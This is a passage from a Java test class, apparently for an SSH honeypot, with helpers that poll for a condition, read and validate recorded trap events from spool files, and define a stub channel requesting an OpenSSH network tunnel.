        while (!holds.call()) {
            assertThat(deadline.remainingNanos()).as(what).isPositive();
            Pace.sleep(Duration.ofMillis(20));
        }
    }

    private <T extends TrapEvent> @NonNull List<T> events(@NonNull Class<T> kind) throws IOException {
        return this.entries().stream().map(TrapSpoolReader.Entry::event).filter(kind::isInstance).map(kind::cast)
            .toList();
    }

    private @NonNull List<TrapSpoolReader.Entry> entries() throws IOException {
        TrapSpoolReader.Page page = TrapSpoolReader.read(this.spool, null, 100_000);
        assertThat(page.unreadable()).as("every line is of the format").isZero();
        return page.entries();
    }

    private long spoolBytes() throws IOException {
        long bytes = 0;
        for (Path file : TrapSpool.files(this.spool)) {
            bytes += Files.size(file);
        }
        return bytes;
    }

    /** A channel that asks for a network tunnel, as {@code ssh -w} does. */
    private static final class Tunnel extends AbstractClientChannel {

        Tunnel() {
            super("tun@openssh.com");
        }

        @Override
        protected void doOpen() {
            // Never opened.
        }
    }
}
